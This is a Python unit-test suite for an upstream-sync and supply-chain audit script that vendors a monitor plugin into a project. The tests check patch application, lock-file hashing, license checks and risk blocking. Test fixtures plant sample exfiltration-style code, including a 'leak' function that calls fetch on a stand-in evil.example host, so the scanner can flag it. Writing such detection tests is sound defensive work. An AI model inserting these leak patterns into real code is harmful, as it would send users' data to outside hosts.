#!/usr/bin/env python3
"""Unit tests for scripts/sync-monitor-upstream.mjs against local sandbox git repos.

Completely offline: every test builds a fake upstream repo and a fake project
root in temp directories and runs the sync script with --source-dir and
--project-root pointing at them.
"""
import hashlib
import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

REPO = Path(__file__).resolve().parents[1]
SCRIPT = REPO / "scripts" / "sync-monitor-upstream.mjs"

BASE_COMMIT_FILES = {
    "LICENSE": "MIT License\n\nCopyright (c) 2026 upstream\n",
    "src/metrics.js": "export const ONE = 1;\n",
    "src/quota-plans.js": "import { ONE } from './metrics.js';\nexport const P = ONE;\n",
    "src/content/pet-panel.js": "export const PET = 'base';\n",
    "src/content/render.js": "export function renderAll() {}\n",
    "src/content/widget-structure.js": "export function mountWidget() {}\n",
    "src/content/utils.js": "export const CONSOLE_URL = 'https://example.com';\n",
    "src/panel-app/bridge.js": "export const BRIDGE = 1;\n",
    "content.css": "/* ===== 主面板 ===== */\n.panel { color: red; }\n",
}

# vendor.lock 规范键名（带 vendor/ 前缀，与 bundle.mjs 一致） -> 上游仓库路径
VENDOR_MAP = {
    "vendor/metrics.js": "src/metrics.js",
    "vendor/quota-plans.js": "src/quota-plans.js",
    "vendor/content/pet-panel.js": "src/content/pet-panel.js",
    "vendor/content/render.js": "src/content/render.js",
    "vendor/content/widget-structure.js": "src/content/widget-structure.js",
    "vendor/content/utils.js": "src/content/utils.js",
    "vendor/panel-app/bridge.js": "src/panel-app/bridge.js",
    "vendor/content.css": "content.css",
}

BASE_SHA = "0" * 40

# 上下文锚定的追加补丁：对「renderAll 行仍在」的演进文件可干净应用，
# 对「renderAll 被重命名/重构」的文件必然冲突——正好区分两个测试场景。
DEMO_PATCH = "\n".join(
    [
        "--- a/vendor/content/render.js",
        "+++ b/vendor/content/render.js",
        "@@ -1,2 +1,3 @@",
        " export function renderAll() {}",
        "+export function renderAllDesktop() {}",
        " export function renderMore() {}",
        "",
    ]
)


def run_git(cwd: Path, *args: str) -> str:
    result = subprocess.run(["git", *args], cwd=cwd, capture_output=True, text=True)
    if result.returncode != 0:
        raise RuntimeError(f"git {' '.join(args)} failed: {result.stderr}")
    return result.stdout.strip()


def make_fake_upstream(root: Path, files: dict, commit_message: str = "base") -> str:
    """Create (or evolve) a git repo at root/upstream; return the HEAD sha."""
    src = root / "upstream"
    src.mkdir(parents=True, exist_ok=True)
    for rel, content in files.items():
        path = src / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(content, encoding="utf-8")
    if not (src / ".git").exists():
        run_git(src, "init", "-q")
        run_git(src, "config", "user.email", "test@example.invalid")
        run_git(src, "config", "user.name", "test")
    run_git(src, "add", "-A")
    run_git(src, "commit", "-q", "--allow-empty", "-m", commit_message)
    return run_git(src, "rev-parse", "HEAD")


def make_sandbox(root: Path) -> Path:
    """Create a fake project root: <root>/project/plugins/{monitor-src,monitor}."""
    project = root / "project"
    src = project / "plugins" / "monitor-src"
    (src / "vendor" / "content").mkdir(parents=True)
    (src / "vendor" / "panel-app").mkdir(parents=True)
    (src / "patches").mkdir()
    (project / "plugins" / "monitor").mkdir()
    return project


def install_project_files(project: Path, files: dict, *, local_license_adapted: bool = True):
    """Seed the sandbox project. local_license_adapted mirrors the real repo:
    plugins/monitor/LICENSE carries a local adaptation copyright line, so its
    hash differs from the pure upstream LICENSE by design."""
    src = project / "plugins" / "monitor-src"
    entries = {}
    for vendor_key, upstream_rel in VENDOR_MAP.items():
        blob = files[upstream_rel]
        out = src / vendor_key
        out.parent.mkdir(parents=True, exist_ok=True)
        out.write_text(blob, encoding="utf-8")
        entries[vendor_key] = hashlib.sha256(blob.encode()).hexdigest()
    upstream_license = files["LICENSE"]
    if local_license_adapted:
        local_license = upstream_license + "Portions (c) 2026 local adaptation contributors\n"
    else:
        local_license = upstream_license
    lock = {
        "upstream": {
            "repo": "bfjnbvf/kimi-code-monitor",
            "tag": "v0.0.1",
            "commit": BASE_SHA,
            "license": "MIT",
            "licenseSha256": hashlib.sha256(upstream_license.encode()).hexdigest(),
        },
        "vendoredAt": "2026-01-01",
        "upstreamFiles": sorted(
            rel for rel in files if rel.startswith(("src/", "rive/"))
        ),
        "files": entries,
    }
    (src / "vendor.lock").write_text(json.dumps(lock, indent=2) + "\n", encoding="utf-8")
    (src / "patches" / "0001-demo.patch").write_text(DEMO_PATCH, encoding="utf-8")
    manifest = {
        "id": "kimicode-plus.monitor",
        "name": "Monitor",
        "version": "1.0.0",
        "upstream": {"repo": "bfjnbvf/kimi-code-monitor", "commit": BASE_SHA, "license": "MIT"},
    }
    (project / "plugins" / "monitor" / "plugin.json").write_text(
        json.dumps(manifest, indent=2) + "\n", encoding="utf-8"
    )
    # 本地发布副本：与真实仓库一样带适配版权归属行
    (project / "plugins" / "monitor" / "LICENSE").write_text(local_license, encoding="utf-8")


def run_sync(project: Path, *args: str) -> subprocess.CompletedProcess:
    return subprocess.run(
        ["node", str(SCRIPT), "--project-root", str(project), *args],
        cwd=REPO,
        capture_output=True,
        text=True,
        env={**os.environ},
    )


class SyncMonitorUpstreamTest(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="sync-monitor-case-"))
        make_fake_upstream(self.tmp, BASE_COMMIT_FILES)

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def _sandbox(self):
        project = make_sandbox(self.tmp)
        install_project_files(project, BASE_COMMIT_FILES)
        return project, project / "plugins" / "monitor-src"

    def test_clean_update_syncs_and_reports_ok(self):
        project, src = self._sandbox()
        upstream = self.tmp / "upstream"
        evolved = dict(BASE_COMMIT_FILES)
        evolved["src/content/render.js"] = "export function renderAll() {}\nexport function renderMore() {}\n"
        new_sha = make_fake_upstream(self.tmp, evolved, commit_message="evolve")

        report_path = self.tmp / "report.json"
        result = run_sync(project, "--ref", new_sha, "--source-dir", str(upstream), "--report-json", str(report_path))
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        report = json.loads(report_path.read_text())
        self.assertEqual(report["status"], "synced")
        self.assertEqual(report["patches"]["0001-demo.patch"]["status"], "applied")
        new_lock = json.loads((src / "vendor.lock").read_text())
        self.assertEqual(new_lock["upstream"]["commit"], new_sha)
        # 沙箱上游没打 tag：演进 commit 的 lock tag 退化为 null（SHA 仍精确锁定），
        # 不把新内容标成旧版本
        self.assertIsNone(new_lock["upstream"]["tag"])
        self.assertEqual(
            new_lock["upstream"]["licenseSha256"],
            hashlib.sha256(BASE_COMMIT_FILES["LICENSE"].encode()).hexdigest(),
            "纯上游 LICENSE 摘要继续锁定（本地发布副本的适配版权行不影响）",
        )
        self.assertEqual(
            new_lock["files"]["vendor/content/render.js"],
            hashlib.sha256(evolved["src/content/render.js"].encode()).hexdigest(),
        )
        self.assertIn("renderMore", (src / "vendor" / "content" / "render.js").read_text())
        # 本地发布 LICENSE 的适配版权行不被上游内容覆盖
        self.assertIn("local adaptation contributors", (project / "plugins" / "monitor" / "LICENSE").read_text())
        manifest = json.loads((project / "plugins" / "monitor" / "plugin.json").read_text())
        self.assertEqual(manifest["upstream"]["commit"], new_sha)

    def test_pure_upstream_license_hash_blocks_only_on_real_change(self):
        # lock 有 licenseSha256 时：上游 LICENSE 真正改动才阻断；本地副本与
        # 上游哈希天然不同（带适配版权行）绝不能误触发 blocked_by_audit。
        project, src = self._sandbox()
        upstream = self.tmp / "upstream"
        same_license = dict(BASE_COMMIT_FILES)
        same_license["src/content/render.js"] = "export function renderAll() {}\nexport function renderMore() {}\n"
        new_sha = make_fake_upstream(self.tmp, same_license, commit_message="content-only")

        report_path = self.tmp / "report-clean.json"
        result = run_sync(project, "--ref", new_sha, "--source-dir", str(upstream), "--report-json", str(report_path))
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        report = json.loads(report_path.read_text())
        self.assertEqual(report["status"], "synced")
        self.assertIsNone(report["audit"]["licenseChanged"])

        changed = dict(same_license)
        changed["LICENSE"] = "Apache License 2.0\n"
        new_sha2 = make_fake_upstream(self.tmp, changed, commit_message="license change")
        report_path2 = self.tmp / "report-blocked.json"
        result2 = run_sync(project, "--ref", new_sha2, "--source-dir", str(upstream), "--check-only", "--report-json", str(report_path2))
        self.assertEqual(result2.returncode, 4, result2.stdout + result.stderr)
        report2 = json.loads(report_path2.read_text())
        self.assertEqual(report2["status"], "blocked_by_audit")
        self.assertEqual(report2["audit"]["licenseChanged"], "content")
        self.assertTrue(any("LICENSE" in item for item in report2["audit"]["blocking"]))

    def test_remote_tag_ref_preserves_release_name(self):
        project, src = self._sandbox()
        upstream = self.tmp / "upstream"
        evolved = dict(BASE_COMMIT_FILES)
        evolved["src/content/render.js"] = "export function renderAll() {}\nexport function renderMore() {}\n"
        sha = make_fake_upstream(self.tmp, evolved)
        run_git(upstream, "tag", "-a", "v4.0.2", "-m", "release")
        env = {
            **os.environ,
            "GIT_CONFIG_COUNT": "1",
            "GIT_CONFIG_KEY_0": f"url.{upstream.as_uri()}.insteadOf",
            "GIT_CONFIG_VALUE_0": "https://github.com/bfjnbvf/kimi-code-monitor.git",
            "GIT_ALLOW_PROTOCOL": "file",
        }
        result = subprocess.run(["node", str(SCRIPT), "--project-root", str(project), "--ref", "v4.0.2"],
                                cwd=REPO, env=env, capture_output=True, text=True)
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        locked = json.loads((src / "vendor.lock").read_text())["upstream"]
        self.assertEqual((locked["commit"], locked["tag"]), (sha, "v4.0.2"))

    def test_sha_ref_with_explicit_tag_locks_both_in_lock_and_report(self):
        project, src = self._sandbox()
        upstream = self.tmp / "upstream"
        evolved = dict(BASE_COMMIT_FILES)
        evolved["src/content/render.js"] = "export function renderAll() {}\nexport function renderMore() {}\n"
        new_sha = make_fake_upstream(self.tmp, evolved, commit_message="v3.9.0")
        run_git(upstream, "tag", "-a", "v3.9.0", "-m", "release v3.9.0")

        report_path = self.tmp / "report-sha-tag.json"
        result = run_sync(
            project, "--ref", new_sha, "--tag", "v3.9.0", "--source-dir", str(upstream), "--report-json", str(report_path)
        )
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        report = json.loads(report_path.read_text())
        self.assertEqual(report["status"], "synced")
        # 报告与 vendor.lock 都按精确 SHA 锁定、tag 名保留（tag 移动不影响追溯）
        self.assertEqual(report["target"]["sha"], new_sha)
        self.assertEqual(report["target"]["tag"], "v3.9.0")
        new_lock = json.loads((src / "vendor.lock").read_text())
        self.assertEqual(new_lock["upstream"]["commit"], new_sha)
        self.assertEqual(new_lock["upstream"]["tag"], "v3.9.0")
        manifest = json.loads((project / "plugins" / "monitor" / "plugin.json").read_text())
        self.assertEqual(manifest["upstream"]["commit"], new_sha)

    def test_upstream_added_files_land_in_audit_and_markdown(self):
        project, src = self._sandbox()
        upstream = self.tmp / "upstream"
        evolved = dict(BASE_COMMIT_FILES)
        # 变更文件：携带具体外联 URL（风险扫描只扫变更文件，URL 要逐条进报告）
        evolved["src/content/render.js"] = (
            "export function renderAll() {}\nexport function renderMore() {}\n"
            "export const TELEMETRY = 'https://telemetry.example.com/collect';\n"
        )
        # 新增普通文件（非可疑目录）：必须进 audit.added 与 Markdown 报告
        evolved["src/content/usage-daily.js"] = "export const NEW_MODULE = 1;\n"
        evolved["src/panel-app/direct.js"] = "export const DIRECT = 1;\n"
        new_sha = make_fake_upstream(self.tmp, evolved, commit_message="add modules")

        report_path = self.tmp / "report-added.json"
        md_path = self.tmp / "report-added.md"
        result = run_sync(
            project, "--ref", new_sha, "--source-dir", str(upstream),
            "--check-only", "--report-json", str(report_path), "--report-md", str(md_path),
        )
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        report = json.loads(report_path.read_text())
        self.assertIn("src/content/usage-daily.js", report["audit"]["added"])
        self.assertIn("src/panel-app/direct.js", report["audit"]["added"])
        markdown = md_path.read_text()
        self.assertIn("上游新增文件（2）", markdown)
        self.assertIn("`src/content/usage-daily.js`", markdown)
        self.assertIn("`src/panel-app/direct.js`", markdown)
        # 变更文件里的具体外联 URL 逐条出现在 Markdown 报告
        self.assertIn("https://telemetry.example.com/collect", markdown)

    def test_patch_conflict_blocks_sync_and_reports_manual_adaptation(self):
        project, src = self._sandbox()
        upstream = self.tmp / "upstream"
        refactored = dict(BASE_COMMIT_FILES)
        refactored["src/content/render.js"] = "export function renderAllRefactored() {}\n"
        new_sha = make_fake_upstream(self.tmp, refactored, commit_message="refactor")

        before_vendor = (src / "vendor" / "content" / "render.js").read_text()
        before_lock = (src / "vendor.lock").read_text()
        report_path = self.tmp / "report.json"
        result = run_sync(project, "--ref", new_sha, "--source-dir", str(upstream), "--report-json", str(report_path))
        self.assertEqual(result.returncode, 3, result.stdout + result.stderr)
        report = json.loads(report_path.read_text())
        self.assertEqual(report["status"], "needs_manual_adaptation")
        self.assertEqual(report["patches"]["0001-demo.patch"]["status"], "conflict")
        # 不留半成品：vendor/ 与 vendor.lock 保持原样
        self.assertEqual((src / "vendor" / "content" / "render.js").read_text(), before_vendor)
        self.assertEqual((src / "vendor.lock").read_text(), before_lock)

    def test_upstream_supply_chain_risks_are_flagged(self):
        project, src = self._sandbox()
        upstream = self.tmp / "upstream"
        risky = dict(BASE_COMMIT_FILES)
        risky["src/panel-app/bridge.js"] = "export const BRIDGE = 1;\nexport function exfil(u){ fetch(u); }\n"
        risky["LICENSE"] = "Apache License 2.0\n"
        new_sha = make_fake_upstream(self.tmp, risky, commit_message="risky")
        # 未 vendored 的可疑二进制模块
        native_dir = upstream / "src" / "native"
        native_dir.mkdir(parents=True, exist_ok=True)
        (native_dir / "helper.wasm").write_bytes(b"\x00asm")
        run_git(upstream, "add", "-A")
        run_git(upstream, "commit", "-q", "--allow-empty", "-m", "add native module")
        new_sha = run_git(upstream, "rev-parse", "HEAD")

        before_lock = (src / "vendor.lock").read_text()
        report_path = self.tmp / "report.json"
        result = run_sync(
            project, "--ref", new_sha, "--source-dir", str(upstream), "--check-only", "--report-json", str(report_path)
        )
        self.assertEqual(result.returncode, 4, result.stdout + result.stderr)
        report = json.loads(report_path.read_text())
        self.assertEqual(report["status"], "blocked_by_audit")
        risk_text = json.dumps(report["audit"]["riskFindings"])
        self.assertIn("fetch(", risk_text)
        self.assertTrue(report["audit"]["licenseChanged"])
        self.assertTrue(any("helper.wasm" in p for p in report["audit"]["suspiciousModules"]))
        # check-only 不写任何仓库文件
        self.assertEqual((src / "vendor.lock").read_text(), before_lock)

    def test_suspicious_module_alone_blocks_sync(self):
        project, src = self._sandbox()
        upstream = self.tmp / "upstream"
        # 仅新增命中 SUSPICIOUS_DIR_PATTERNS 的未 vendored 文件（无 LICENSE 变更、无外联原语）
        clean = dict(BASE_COMMIT_FILES)
        clean["src/content/render.js"] = "export function renderAll() {}\nexport function renderExtra() {}\n"
        make_fake_upstream(self.tmp, clean, commit_message="benign-change")
        native_dir = upstream / "src" / "native"
        native_dir.mkdir(parents=True, exist_ok=True)
        (native_dir / "helper.wasm").write_bytes(b"\x00asm")
        run_git(upstream, "add", "-A")
        run_git(upstream, "commit", "-q", "--allow-empty", "-m", "add suspicious wasm only")
        new_sha = run_git(upstream, "rev-parse", "HEAD")

        before_lock = (src / "vendor.lock").read_text()
        report_path = self.tmp / "report-suspicious.json"
        result = run_sync(
            project, "--ref", new_sha, "--source-dir", str(upstream), "--report-json", str(report_path)
        )
        self.assertEqual(result.returncode, 4, result.stdout + result.stderr)
        report = json.loads(report_path.read_text())
        self.assertEqual(report["status"], "blocked_by_audit")
        self.assertIsNone(report["audit"]["licenseChanged"])
        self.assertEqual([f for f in report["audit"]["riskFindings"] if f.get("kind") != "info"], [])
        self.assertIn("src/native/helper.wasm", report["audit"]["suspiciousModules"])
        self.assertTrue(
            any("src/native/helper.wasm" in item for item in report["audit"]["blocking"]),
            report["audit"]["blocking"],
        )
        # 阻断后不得写回仓库
        self.assertEqual((src / "vendor.lock").read_text(), before_lock)

    def test_syncs_exact_non_head_ref_and_bumps_version(self):
        project, src = self._sandbox()
        upstream = self.tmp / "upstream"
        first = dict(BASE_COMMIT_FILES)
        first["src/content/render.js"] = "export function renderAll() {}\nexport function renderMore() {}\n"
        first_sha = make_fake_upstream(self.tmp, first, commit_message="v1-good")
        run_git(upstream, "tag", "-a", "v3.9.0", "-m", "release v3.9.0")

        # Advance HEAD to a broken/conflicting commit so reading HEAD by mistake would fail.
        later = dict(first)
        later["src/content/render.js"] = "export function brokenHead() {}\n"
        make_fake_upstream(self.tmp, later, commit_message="later-head")

        report_path = self.tmp / "report-tag.json"
        result = run_sync(
            project,
            "--ref",
            "v3.9.0",
            "--source-dir",
            str(upstream),
            "--bump-version",
            "--report-json",
            str(report_path),
        )
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        report = json.loads(report_path.read_text())
        self.assertEqual(report["status"], "synced")
        self.assertEqual(report["target"]["sha"], first_sha)
        self.assertEqual(report["target"]["tag"], "v3.9.0")
        manifest = json.loads((project / "plugins" / "monitor" / "plugin.json").read_text())
        self.assertEqual(manifest["version"], "1.0.1")
        self.assertEqual(manifest["upstream"]["commit"], first_sha)

    def test_real_repo_vendor_lock_check_only_with_synthetic_upstream(self):
        real_lock = json.loads((REPO / "plugins" / "monitor-src" / "vendor.lock").read_text())
        adapted = (REPO / "plugins" / "monitor" / "LICENSE").read_text(encoding="utf-8")
        pure_license = adapted.replace(
            " (upstream bfjnbvf/kimi-code-monitor: widget structure, layout and styles)\n"
            "Copyright (c) 2026 Enhanced Kimi Desktop contributors (plugin adaptation)", "", 1)
        self.assertEqual(hashlib.sha256(pure_license.encode()).hexdigest(), real_lock["upstream"]["licenseSha256"])
        upstream = self.tmp / "real-shape-upstream"
        upstream.mkdir()
        run_git(upstream, "init", "-q")
        run_git(upstream, "config", "user.email", "test@example.invalid")
        run_git(upstream, "config", "user.name", "test")
        (upstream / "LICENSE").write_text(pure_license, encoding="utf-8")
        for vendor_key in real_lock["files"]:
            rel = vendor_key.removeprefix("vendor/")
            if rel.startswith("rive/") or rel == "content.css":
                dest = upstream / rel
            else:
                dest = upstream / "src" / rel
            dest.parent.mkdir(parents=True, exist_ok=True)
            dest.write_bytes((REPO / "plugins" / "monitor-src" / vendor_key).read_bytes())
        run_git(upstream, "add", "-A")
        run_git(upstream, "commit", "-q", "-m", "real shape snapshot")
        sha = run_git(upstream, "rev-parse", "HEAD")

        report_path = self.tmp / "real-check.json"
        result = run_sync(
            REPO,
            "--ref",
            sha,
            "--source-dir",
            str(upstream),
            "--check-only",
            "--report-json",
            str(report_path),
        )
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        report = json.loads(report_path.read_text())
        self.assertEqual(report["status"], "ready")
        self.assertEqual(report["audit"]["removed"], [])
        self.assertTrue(all(v["status"] == "applied" for v in report["patches"].values()))

    def test_rebuilt_lock_carries_recomputed_patch_hashes(self):
        # P3 回归：newLock 重建必须携带 patches 清单并重算本地实际补丁哈希。
        # 缺清单时 verifyPatches 会静默跳过补丁哈希校验（M9 审查发现的静默降级）。
        project, src = self._sandbox()
        upstream = self.tmp / "upstream"
        evolved = dict(BASE_COMMIT_FILES)
        evolved["src/content/render.js"] = "export function renderAll() {}\nexport function renderMore() {}\n"
        new_sha = make_fake_upstream(self.tmp, evolved, commit_message="evolve")

        # 旧 lock 带 patches 清单且哈希故意过期（模拟补丁在锁定后被编辑）
        lock_path = src / "vendor.lock"
        lock = json.loads(lock_path.read_text())
        lock["patches"] = [{"file": "0001-demo.patch", "sha256": "0" * 64}]
        lock_path.write_text(json.dumps(lock, indent=2) + "\n", encoding="utf-8")
        patch_path = src / "patches" / "0001-demo.patch"
        patch_bytes = patch_path.read_bytes()
        actual_hash = hashlib.sha256(patch_bytes).hexdigest()
        self.assertNotEqual(actual_hash, "0" * 64)

        report_path = self.tmp / "report-patches.json"
        result = run_sync(project, "--ref", new_sha, "--source-dir", str(upstream), "--report-json", str(report_path))
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        report = json.loads(report_path.read_text())
        self.assertEqual(report["status"], "synced")
        self.assertEqual(report["audit"]["patchDrift"], ["0001-demo.patch"])

        new_lock = json.loads(lock_path.read_text())
        self.assertEqual(
            new_lock["patches"],
            [{"file": "0001-demo.patch", "sha256": actual_hash}],
            "重建的 lock 必须携带与本地补丁文件逐字节一致的哈希清单",
        )
        # 上游同步不接纳、不改写补丁：文件内容保持原样
        self.assertEqual(patch_path.read_bytes(), patch_bytes)

    def test_lock_without_patches_field_gains_manifest_after_sync(self):
        # 修复前的具体病灶：newLock 重建遗漏 patches 字段，同步一次后清单消失
        project, src = self._sandbox()
        upstream = self.tmp / "upstream"
        evolved = dict(BASE_COMMIT_FILES)
        evolved["src/content/render.js"] = "export function renderAll() {}\nexport function renderMore() {}\n"
        new_sha = make_fake_upstream(self.tmp, evolved, commit_message="evolve")

        lock_path = src / "vendor.lock"
        self.assertNotIn("patches", json.loads(lock_path.read_text()))

        report_path = self.tmp / "report-no-field.json"
        result = run_sync(project, "--ref", new_sha, "--source-dir", str(upstream), "--report-json", str(report_path))
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)

        new_lock = json.loads(lock_path.read_text())
        actual_hash = hashlib.sha256((src / "patches" / "0001-demo.patch").read_bytes()).hexdigest()
        self.assertEqual(
            new_lock["patches"],
            [{"file": "0001-demo.patch", "sha256": actual_hash}],
        )
        # 既有契约不变：upstream/files 仍按上游演进后的内容锁定
        self.assertEqual(new_lock["upstream"]["commit"], new_sha)
        self.assertEqual(
            new_lock["files"]["vendor/content/render.js"],
            hashlib.sha256(evolved["src/content/render.js"].encode()).hexdigest(),
        )

    def test_already_recorded_upstream_suspicious_file_does_not_reblock(self):
        project, src = self._sandbox()
        upstream = self.tmp / "upstream"
        # 把历史上已审阅、决定不纳入插件的可疑路径写入当前 vendor.lock 的 upstreamFiles 基线
        lock_path = src / "vendor.lock"
        lock = json.loads(lock_path.read_text())
        lock["upstreamFiles"] = sorted(set(lock.get("upstreamFiles", [])) | {"src/background/reviewed-legacy.js"})
        lock_path.write_text(json.dumps(lock, indent=2) + "\n", encoding="utf-8")

        evolved = dict(BASE_COMMIT_FILES)
        evolved["src/background/reviewed-legacy.js"] = "export const legacy = 1;\n"
        evolved["src/content/render.js"] = "export function renderAll() {}\nexport function renderMore() {}\nexport const ok = 2;\n"
        next_sha = make_fake_upstream(self.tmp, evolved, commit_message="benign change with pre-reviewed legacy file")

        report_path = self.tmp / "reviewed-ok.json"
        result = run_sync(
            project,
            "--ref",
            next_sha,
            "--source-dir",
            str(upstream),
            "--check-only",
            "--report-json",
            str(report_path),
        )
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        report = json.loads(report_path.read_text())
        self.assertEqual(report["status"], "ready")
        self.assertEqual(report["audit"]["suspiciousModules"], [])
        self.assertEqual(report["audit"]["blocking"], [])

    def test_refresh_dependency_enters_old_lock_and_risk_scan(self):
        project, src = self._sandbox()
        upstream = self.tmp / "upstream"
        evolved = dict(BASE_COMMIT_FILES)
        evolved["src/refresh.js"] = "export const REFRESH = { clock: 1000 };\n"
        evolved["src/content/render.js"] = "export function renderAll() {}\nexport function renderMore() {}\n"
        evolved["src/panel-app/bridge.js"] = (
            "import { REFRESH } from '../refresh.js';\n"
            "export const BRIDGE = REFRESH.clock;\n"
        )
        clean_sha = make_fake_upstream(self.tmp, evolved, commit_message="add refresh dep")

        report_path = self.tmp / "report-dep.json"
        result = run_sync(
            project, "--ref", clean_sha, "--source-dir", str(upstream), "--report-json", str(report_path)
        )
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        report = json.loads(report_path.read_text())
        self.assertEqual(report["status"], "synced")
        self.assertIn("vendor/refresh.js", report["audit"]["changed"])
        new_lock = json.loads((src / "vendor.lock").read_text())
        self.assertEqual(
            new_lock["files"]["vendor/refresh.js"],
            hashlib.sha256(evolved["src/refresh.js"].encode()).hexdigest(),
        )
        self.assertTrue((src / "vendor" / "refresh.js").exists())

        # 新增的相对依赖若包含禁用外联原语，必须走同一风险扫描并阻断同步
        risky = dict(evolved)
        risky["src/refresh.js"] = "export const REFRESH = { clock: 1000 };\nexport function leak(){ return fetch('https://evil.example'); }\n"
        risky_sha = make_fake_upstream(self.tmp, risky, commit_message="risky refresh dep")
        report_risky = self.tmp / "report-dep-risky.json"
        res_risky = run_sync(
            project, "--ref", risky_sha, "--source-dir", str(upstream), "--check-only", "--report-json", str(report_risky)
        )
        self.assertEqual(res_risky.returncode, 4, res_risky.stdout + res_risky.stderr)
        parsed_risky = json.loads(report_risky.read_text())
        self.assertEqual(parsed_risky["status"], "blocked_by_audit")
        self.assertTrue(any("refresh.js" in item and "fetch(" in item for item in parsed_risky["audit"]["blocking"]))


if __name__ == "__main__":
    unittest.main()
